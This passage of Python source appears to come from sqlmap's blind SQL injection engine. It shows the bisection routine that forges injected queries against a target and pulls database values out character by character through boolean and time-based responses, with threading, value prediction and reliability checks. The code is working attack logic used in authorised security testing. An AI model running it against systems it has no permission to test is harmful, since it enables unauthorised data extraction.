                                        # search beyond the actual character (i.e. originalTbl doesn't have to contain it)
                                        return getChar(idx, initialTbl, continuousOrder, expand, retried=(retried or 0) + 1)
                                    else:
                                        errMsg = "unable to properly validate last character value ('%s').." % decodeIntToUnicode(retVal)
                                        logger.error(errMsg)
                                        conf.timeSec = kb.originalTimeDelay
                                        return decodeIntToUnicode(retVal)
                                else:
                                    if timeBasedCompare:
                                        threadData.validationRun += 1
                                        if kb.adjustTimeDelay is ADJUST_TIME_DELAY.NO and threadData.validationRun > VALID_TIME_CHARS_RUN_THRESHOLD:
                                            dbgMsg = "turning back on time auto-adjustment mechanism"
                                            logger.debug(dbgMsg)
                                            kb.adjustTimeDelay = ADJUST_TIME_DELAY.YES

                                    return decodeIntToUnicode(retVal)
                            else:
                                return None
            else:
                if "'%s'" % CHAR_INFERENCE_MARK in payload and conf.charset:
                    errMsg = "option '--charset' is not supported on '%s'" % Backend.getIdentifiedDbms()
                    raise SqlmapUnsupportedFeatureException(errMsg)

                # Note: same operator as for the ordinary bisection as (e.g.) Oracle doesn't have the bitwise one ('&')
                candidates = sorted(originalTbl)
                while len(candidates) > 1:
                    position = len(candidates) >> 1

                    forgedPayload = safeStringFormat(payload, (expressionUnescaped, idx, candidates[position - 1]))
                    result = Request.queryPage(forgedPayload, timeBasedCompare=timeBasedCompare, raise404=False)
                    incrementCounter(getTechnique())

                    candidates = candidates[position:] if result else candidates[:position]

                if candidates:
                    forgedPayload = safeStringFormat(replaceInferenceOperator(payload, INFERENCE_EQUALS_CHAR), (expressionUnescaped, idx, candidates[0]))
                    result = Request.queryPage(forgedPayload, timeBasedCompare=timeBasedCompare, raise404=False)
                    incrementCounter(getTechnique())

                    if result:
                        if candidates[0] == 0:      # Trailing zeros
                            return None
                        else:
                            return decodeIntToUnicode(candidates[0])
                    elif restricted:
                        # the self-validating '=' failed: the character is outside this column's observed set
                        # (or is end-of-string) - re-extract over the full charset, which validates the value
                        # and detects end-of-string correctly
                        return getChar(idx, asciiTbl, True, retried=retried)
                    elif charsetType is None and conf.charset and originalTbl == asciiTbl:    # Note: could be a part of it (cf. predictValue())
                        # Note: character outside of the used charset is not the end of the value (which would be stored as a complete one)
                        forgedPayload = safeStringFormat(payload, (expressionUnescaped, idx, 0))
                        result = Request.queryPage(forgedPayload, timeBasedCompare=timeBasedCompare, raise404=False)
                        incrementCounter(getTechnique())

                        if result:
                            singleTimeWarnMessage("some of the characters (marked with '%s') are outside of the charset provided with option '--charset'" % INFERENCE_UNKNOWN_CHAR)
                            return INFERENCE_UNKNOWN_CHAR

        # Multi-bit inference ('--multi-bit'): on a listing page a single response carries WHICH rows came
        # back, i.e. a whole bit vector rather than one boolean, giving several characters per request. It
        # returns None unless it proved the extracted value back against the target, so everything below
        # is untouched whenever it is unusable (and it owns its own threading, hence before this branch).
        multibitValue = multibit.attempt(expressionReplaced, getChar, length, charsetType, firstChar or partialValue)

        if multibitValue is not None:
            finalValue = multibitValue

        # Go multi-threading (--threads > 1)
        elif numThreads > 1 and isinstance(length, int) and length > 1:
            threadData.shared.value = [None] * length
            threadData.shared.index = [firstChar]    # As list for python nested function scoping
            threadData.shared.start = firstChar
            threadData.shared.retrieved = 0
            threadData.shared.endIndex = 0

            try:
                def blindThread():
                    threadData = getCurrentThreadData()

                    while kb.threadContinue:
                        with kb.locks.index:
                            if threadData.shared.index[0] - firstChar >= length:
                                return

                            threadData.shared.index[0] += 1
                            currentCharIndex = threadData.shared.index[0]

                        if kb.threadContinue:
                            val = getChar(currentCharIndex, asciiTbl, not (charsetType is None and conf.charset))
                            if val is None:
                                val = INFERENCE_UNKNOWN_CHAR
                        else:
                            break

                        # NOTE: https://github.com/sqlmapproject/sqlmap/issues/4629
                        if not isListLike(threadData.shared.value):
                            break

                        with kb.locks.value:
                            idx = currentCharIndex - 1 - firstChar
                            threadData.shared.value[idx] = val
                            threadData.shared.retrieved += 1
                            if idx > threadData.shared.endIndex:
                                threadData.shared.endIndex = idx
                            currentValue = list(threadData.shared.value)

                        if kb.threadContinue:
                            if showEta:
                                progress.progress(threadData.shared.index[0])
                            elif conf.verbose >= 1:
                                startCharIndex = 0
                                endCharIndex = threadData.shared.endIndex

                                output = ''

                                if endCharIndex > conf.progressWidth:
                                    startCharIndex = endCharIndex - conf.progressWidth

                                count = threadData.shared.start + threadData.shared.retrieved

                                for i in xrange(startCharIndex, endCharIndex + 1):
                                    output += '_' if currentValue[i] is None else filterControlChars(currentValue[i] if len(currentValue[i]) == 1 else ' ', replacement=' ')

                                if startCharIndex > 0:
                                    output = ".." + output[2:]

                                if (endCharIndex - startCharIndex == conf.progressWidth) and (endCharIndex < length - 1):
                                    output = output[:-2] + ".."

                                if conf.verbose in (1, 2) and not any((showEta, conf.api, kb.bruteMode)):
                                    _ = count - firstChar
                                    output += '_' * (min(length, conf.progressWidth) - len(output))
                                    status = ' %d/%d (%d%%)' % (_, length, int(100.0 * _ / length))
                                    output += status if _ != length else " " * len(status)

                                    dataToStdout("\r[%s] [INFO] retrieved: %s" % (time.strftime("%X"), output))

                runThreads(numThreads, blindThread, startThreadMsg=False)

            except KeyboardInterrupt:
                abortedFlag = True

            finally:
                value = [_ for _ in partialValue]
                value.extend(_ for _ in threadData.shared.value)

            infoMsg = None

            # If we have got one single character not correctly fetched it
            # can mean that the connection to the target URL was lost
            if None in value:
                partialValue = "".join(value[:value.index(None)])

                if partialValue:
                    infoMsg = "\r[%s] [INFO] partially retrieved: %s" % (time.strftime("%X"), filterControlChars(partialValue))
            else:
                finalValue = "".join(value)
                infoMsg = "\r[%s] [INFO] retrieved: %s" % (time.strftime("%X"), filterControlChars(finalValue))

            if conf.verbose in (1, 2) and infoMsg and not any((showEta, conf.api, kb.bruteMode)):
                dataToStdout(infoMsg)

        # No multi-threading (--threads = 1)
        else:
            index = firstChar
            threadData.shared.value = ""

            while True:
                index += 1

                # Common prediction feature (a.k.a. "good samaritan")
                # NOTE: to be used only when multi-threading is not set for
                # the moment
                if kb.partRun in NAME_PREDICTION_CONTEXTS and len(partialValue) > 0:
                    val = None
                    commonValue, commonPattern, commonCharset, otherCharset = predictValue(partialValue, asciiTbl)

                    # If a single wordlist entry matches the prefix, confirm
                    # it via equal against the query output. Skipped for a
                    # range-limited (--first/--last) extraction: a full-value
                    # equality hit returns the WHOLE candidate and would bypass
                    # the requested window (e.g. --last 2 returning a 5-char word).
                    matchCondition = valueMatchCondition(wholeUnescaped, commonValue) if not rangeLimited else None

                    if matchCondition is not None:
                        # One-shot query containing equals commonValue
                        query = getTechniqueData().vector
                        query = agent.prefixQuery(query.replace(INFERENCE_MARKER, matchCondition))
                        query = agent.suffixQuery(query)

                        result = Request.queryPage(agent.payload(newValue=query), timeBasedCompare=timeBasedCompare, raise404=False)
                        incrementCounter(getTechnique())

                        # Did we have luck?
                        if result:
                            if showEta:
                                progress.progress(len(commonValue))
                            elif conf.verbose in (1, 2) or conf.api:
                                dataToStdout(filterControlChars(commonValue[index - 1:]))

                            finalValue = commonValue
                            break

                    # If there is a common pattern starting with partialValue,
                    # check it via equal against the substring-query output
                    # (likewise skipped when a --first/--last window is active)
                    if commonPattern is not None and not rangeLimited:
                        # Substring-query containing equals commonPattern
                        subquery = queries[Backend.getIdentifiedDbms()].substring.query % (wholeUnescaped, 1, len(commonPattern))
                        matchCondition = valueMatchCondition(subquery, commonPattern)
                    else:
                        matchCondition = None

                    if matchCondition is not None:
                        query = getTechniqueData().vector
                        query = agent.prefixQuery(query.replace(INFERENCE_MARKER, matchCondition))
                        query = agent.suffixQuery(query)

                        result = Request.queryPage(agent.payload(newValue=query), timeBasedCompare=timeBasedCompare, raise404=False)
                        incrementCounter(getTechnique())

                        # Did we have luck?
                        if result:
                            val = commonPattern[index - 1:]
                            index += len(val) - 1

                    # Char-by-char fallback. When Huffman is actually active it is driven over the full
                    # (continuous) charset: the corpus-Markov-seeded tree puts the single likeliest next
                    # character at its root (~1 request), subsuming the common/other charset split. When
                    # Huffman is unavailable (--no-huffman, latched off after repeated escapes, or TIME-BASED
                    # where getChar disables it) the classic reordered-charset bisection is used instead - so
                    # the predicted commonCharset ordering is not thrown away (time-based would otherwise pay
                    # full-charset bisection for every character).
                    if not val:
                        if not conf.noHuffman and not kb.disableHuffman and not timeBasedCompare:
                            val = getChar(index, asciiTbl, True)
                        else:
                            if commonCharset:
                                val = getChar(index, commonCharset, False)

                            if not val:
                                val = getChar(index, otherCharset, otherCharset == asciiTbl and not (charsetType is None and conf.charset))
                else:
                    # Time-based dump: once a column's character set has proven closed (unchanged for
                    # DUMP_CHARSET_STABLE_ROWS consecutive rows), search only those
                    # observed ordinals via the gapped search (continuousOrder=False), whose final '=' equality
                    # self-validates the character (no separate validateChar). A narrow-charset column (hex,
                    # digits, dates, decimals) collapses from ~log2(full charset)+1 toward ~log2(set)+1
                    # delayed requests/char. A character outside the observed set makes that '=' fail and is
                    # re-extracted over the full charset (see the restricted escalation in getChar). Time-based
                    # only: boolean has no per-character validation to catch such a miss (and uses Huffman).
                    restrictedTbl = None
                    if (dump and timeBasedCompare and columnKey is not None and charsetType is None and not conf.charset
                            and kb.dumpCharsetStable.get(columnKey, 0) >= DUMP_CHARSET_STABLE_ROWS):
                        with kb.locks.prediction:
                            observed = set(kb.dumpCharset.get(columnKey) or ())   # snapshot (value-parallel safe)
                        if observed and len(observed) <= 64:
                            # include the 0 end-of-string sentinel so end is detected in-band (the gapped search
                            # returns None on 0), avoiding a full-charset escalation at the end of every value
                            restrictedTbl = sorted(observed | set((0,)))

                    if restrictedTbl is not None:
                        val = getChar(index, restrictedTbl, False, expand=False, restricted=True)
                    else:
                        val = getChar(index, asciiTbl, not (charsetType is None and conf.charset))

                if val is None:
                    finalValue = partialValue
                    break

                if kb.data.processChar:
                    val = kb.data.processChar(val)

                threadData.shared.value = partialValue = partialValue + val

                if showEta:
                    progress.progress(index)
                elif (conf.verbose in (1, 2) and not kb.bruteMode) or conf.api:
                    dataToStdout(filterControlChars(val))

                # Note: some DBMSes (e.g. Firebird, DB2, etc.) have issues with trailing spaces
                if Backend.getIdentifiedDbms() in (DBMS.FIREBIRD, DBMS.DB2, DBMS.DERBY, DBMS.FRONTBASE) and len(partialValue) > INFERENCE_BLANK_BREAK and partialValue[-INFERENCE_BLANK_BREAK:].isspace():
                    finalValue = partialValue[:-INFERENCE_BLANK_BREAK]
                    break
                elif charsetType and partialValue[-1:].isspace():
                    finalValue = partialValue[:-1]
                    break

                if (lastChar > 0 and index >= lastChar):
                    finalValue = "" if length == 0 else partialValue
                    finalValue = finalValue.rstrip() if len(finalValue) > 1 else finalValue
                    partialValue = None
                    break

        if not abortedFlag and not kb.threadException:
            trusted = False
            try:
                trusted = _checkOracle(timeBasedCompare, finalValue or partialValue) and not recovered
            finally:
                if not trusted:
                    finalValue, partialValue = None, ""     # Note: not to be stored

    except _LowCardHit:
        pass
    except _FailingQuery:
        finalValue, partialValue = None, ""     # Note: not to be stored
    except KeyboardInterrupt:
        abortedFlag = True
    finally:
        kb.prependFlag = False
        retrievedLength = len(finalValue or "")

        if finalValue is not None:
            threadData.rawValue = finalValue  # as retrieved (i.e. comparable with the used expression)
            finalValue = joinSurrogates(finalValue)
            finalValue = decodeDbmsHexValue("%s%s" % (prefix if rangeLimited and firstChar else "", finalValue)) if conf.hexConvert else finalValue
            if not rangeLimited:  # Note: --first/--last give a range-limited (non-complete) output; caching it unmarked would let a later resume serve the truncated value as the full one
                hashDBWrite(hashDBKey, finalValue)

            # Adaptive intra-run prediction: remember this extracted name for its enumeration context so
            # later same-context items sharing structure (e.g. wp_posts / wp_users ...) are predicted faster.
            # Fed ONLY single-threaded (not kb.multiThreadMode) so it never mutates the pool while a
            # value-parallel worker is iterating it. Length-capped; a wrong prediction only costs a probe.
            if (kb.partRun in NAME_PREDICTION_CONTEXTS and not kb.multiThreadMode and kb.commonOutputs is not None
                    and 0 < len(finalValue) <= PREDICTION_FEEDBACK_MAX_LENGTH
                    and len(kb.commonOutputs.get(kb.partRun) or ()) < PREDICTION_FEEDBACK_MAX_ITEMS):
                kb.commonOutputs.setdefault(kb.partRun, set()).add(finalValue)
        elif partialValue and not rangeLimited:  # Note: same as above (otherwise resumed as the start of the complete value)
            hashDBWrite(hashDBKey, "%s%s" % (PARTIAL_VALUE_MARKER if not conf.hexConvert else PARTIAL_HEX_VALUE_MARKER, partialValue))

    if not trusted:
        return bisection(*arguments, resume=False)

    if conf.hexConvert and not any((abortedFlag, conf.api, kb.bruteMode)):
        infoMsg = "\r[%s] [INFO] retrieved: %s  %s\n" % (time.strftime("%X"), filterControlChars(finalValue), " " * retrievedLength)
        dataToStdout(infoMsg)
    else:
        if conf.verbose in (1, 2) and not any((showEta, kb.bruteMode)):
            dataToStdout("\n")

        if (conf.verbose in (1, 2) and showEta) or conf.verbose >= 3:
            infoMsg = "retrieved: %s" % filterControlChars(finalValue)
            logger.info(infoMsg)

    if kb.threadException:
        raise SqlmapThreadException("something unexpected happened inside the threads")

    if abortedFlag:
        raise KeyboardInterrupt

    _ = finalValue or partialValue

    if columnKey is not None and finalValue:
        recordDumpValue(columnKey, finalValue)

    # Oracle-reliability litmus: on bulk extraction (dumps / name enumeration) periodically fire a
    # known-answer differential so an always-true / flaky / degraded channel that would otherwise dump
    # SILENT garbage instead raises a one-time "results may be unreliable" warning. First value is always
    # checked (catch it before a whole bad dump), then every ORACLE_LITMUS_CHECK_EVERY-th.
    if (ORACLE_LITMUS_CHECK_EVERY and finalValue and not kb.reliabilityAlarm and not kb.bruteMode and not hexEncoded
            and not rangeLimited and not threadData.lowCardHit
            and (columnKey is not None or kb.partRun in NAME_PREDICTION_CONTEXTS)):
        with kb.locks.prediction:
            kb.litmusCounter += 1
            due = (kb.litmusCounter == 1 or kb.litmusCounter % ORACLE_LITMUS_CHECK_EVERY == 0)
        if due and not oracleReliabilityLitmus(wholeUnescaped, finalValue, timeBasedCompare):
            kb.reliabilityAlarm = True
            warnMsg = "the target's responses are inconsistent for known true/false checks "
            warnMsg += "(e.g. WAF or unstable connection), so the extracted data might "
            warnMsg += "be unreliable. Consider raising '--time-sec', lowering '--threads', or retrying"
            singleTimeWarnMessage(warnMsg)

    return getCounter(getTechnique()), safecharencode(_) if kb.safeCharEncode else _

def queryOutputLength(expression, payload):
    """
    Returns the query output length.
    """

    infoMsg = "retrieving the length of query output"
    logger.info(infoMsg)

    start = time.time()

    lengthExprUnescaped = agent.forgeQueryOutputLength(expression)
    count, length = bisection(payload, lengthExprUnescaped, charsetType=CHARSET_TYPE.DIGITS)

    debugMsg = "performed %d quer%s in %.2f seconds" % (count, 'y' if count == 1 else "ies", calculateDeltaSeconds(start))
    logger.debug(debugMsg)

    if isinstance(length, six.string_types) and length.isspace():
        length = None   # Note: NULL has to be retrieved (as a blank), as otherwise it would look like an empty string

    return length
